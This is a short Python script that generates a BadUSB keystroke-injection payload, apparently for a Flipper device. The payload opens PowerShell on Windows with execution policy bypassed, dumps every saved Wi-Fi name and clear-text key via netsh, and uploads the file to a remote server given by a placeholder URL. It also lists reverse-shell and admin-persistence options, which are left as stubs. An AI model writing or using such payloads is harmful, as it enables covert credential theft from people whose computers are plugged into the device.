#!/usr/bin/env python3
"""BadUSB Payload Generator for Ultimate Flipper Hacking"""
import argparse

def generate_wifi_exfil(server):
    return f'''DELAY 2000
GUI r
DELAY 500
STRING powershell -ep bypass -nop -c "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;$profiles=netsh wlan show profiles|Select-String 'All User Profile'|ForEach-Object{{($_-split':')[1].Trim()}};$creds=@();foreach($p in $profiles){{$k=netsh wlan show profile name=\\"$p\\" key=clear|Select-String 'Key Content'|ForEach-Object{{($_-split':')[1].Trim()}};$creds+='SSID:'+$p+' KEY:'+$k}};$creds|Out-File $env:TEMP\\wifi.txt;Invoke-WebRequest -Uri {server} -Method POST -InFile $env:TEMP\\wifi.txt -ContentType text/plain"
ENTER'''

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument('--target', choices=['windows','linux','mac'], default='windows')
    parser.add_argument('--attack', choices=['wifi_exfil','admin_persist','reverse_shell'], default='wifi_exfil')
    parser.add_argument('--exfil_url', default='http://YOUR-SERVER.com/upload')
    parser.add_argument('--output', default='generated_payload.txt')
    args = parser.parse_args()
    if args.attack == 'wifi_exfil' and args.target == 'windows':
        payload = generate_wifi_exfil(args.exfil_url)
    else:
        payload = 'REM Customize your attack here\nDELAY 1000\nGUI r\nSTRING your command'
    with open(args.output, 'w') as f:
        f.write(payload)
    print(f'Generated {args.output} for {args.target} {args.attack}')